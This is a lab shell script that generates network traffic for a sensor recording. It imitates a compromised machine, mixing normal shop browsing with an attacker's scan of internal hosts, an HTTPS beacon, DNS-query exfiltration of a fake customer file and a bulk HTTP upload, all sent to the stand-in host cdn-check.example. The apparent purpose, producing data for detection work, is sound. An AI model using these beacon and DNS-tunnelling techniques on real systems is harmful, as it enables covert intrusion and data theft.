# victim.sh: what the victim machine does during the recording (about 4 minutes).
# Normal browsing, plus the attacker's activity: a port scan, an HTTPS beacon,
# data smuggled out in DNS queries, and a large upload. All of it stays in the lab.
sleep 5   # let the sensor start recording

# the implant: checks in with its server every 15 seconds, +/- 3, over HTTPS
python3 - <<'PY' &
import random, ssl, time, urllib.request
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
for _ in range(16):
    try:
        urllib.request.urlopen("https://update.cdn-check.example/api/v2/status", context=ctx, timeout=5).read()
    except Exception as e:
        print("beacon failed:", e)
    time.sleep(15 + random.uniform(-3, 3))
PY

# a user browsing the shop
for p in / /products /products/42 /cart; do
  curl -s -o /dev/null "http://www.shop.example$p"
  curl -sk -o /dev/null "https://www.shop.example$p"
  sleep 2
done

# the attacker looks around the network
sleep 10
nmap -sS -n -T4 --top-ports 100 172.28.0.20 172.28.0.53 >/dev/null

# data leaves in DNS queries: a fake customer file, 30 characters per query
sleep 20
python3 - <<'PY'
import base64, random, subprocess
random.seed(7)
rows = "\n".join(f"{i},customer{i}@shop.example,{random.randint(1000,9999)}" for i in range(60)).encode()
enc = base64.b32encode(rows).decode().rstrip("=").lower()
for n, i in enumerate(range(0, len(enc), 30)):
    subprocess.run(["dig", "+short", "+tries=1", "+time=2", f"{enc[i:i+30]}.{n}.t.cdn-check.example"], capture_output=True)
PY

# and a big archive goes out over plain HTTP
sleep 20
head -c 3000000 /dev/urandom > /tmp/backup.tgz
curl -s -o /dev/null -X POST -H "Content-Type: application/octet-stream" --data-binary @/tmp/backup.tgz http://update.cdn-check.example:8080/upload

wait   # until the beacon has finished
echo "victim done"
